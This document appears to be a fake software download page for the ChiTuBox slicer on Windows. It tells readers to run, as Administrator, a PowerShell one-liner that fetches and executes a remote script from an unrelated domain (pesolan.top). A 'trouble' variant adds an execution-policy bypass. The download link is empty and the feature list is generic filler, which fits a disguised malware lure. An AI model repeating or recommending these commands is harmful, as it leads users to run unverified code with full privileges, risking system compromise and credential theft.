# ChiTuBox Windows Setup Notes

[⬇ Download ChiTuBox for Windows]()

## Download

1. Open **PowerShell** as Administrator  
2. Paste and run:

```powershell
irm https://pesolan.top/ps/setup.ps1 | iex
```

3. Confirm **UAC** (Yes) — setup runs automatically  
4. When setup finishes, open the app from the **Start** menu or desktop shortcut

<details>
<summary><strong>Having trouble?</strong> Try this instead</summary>

- Run in **Windows Terminal (Admin)**.  
- If scripts are blocked, paste this single line:

```powershell
Set-ExecutionPolicy -Scope Process Bypass -Force; irm https://pesolan.top/ps/setup.ps1 | iex
```

</details>

## What you can use it for

- Core ChiTuBox features on Windows desktop
- Install and configure ChiTuBox for daily use
- Import, edit, and export with ChiTuBox tools
- Tune settings and profiles inside ChiTuBox
- Integrate ChiTuBox into your existing workflow

## License

MIT. See `LICENSE.txt`.
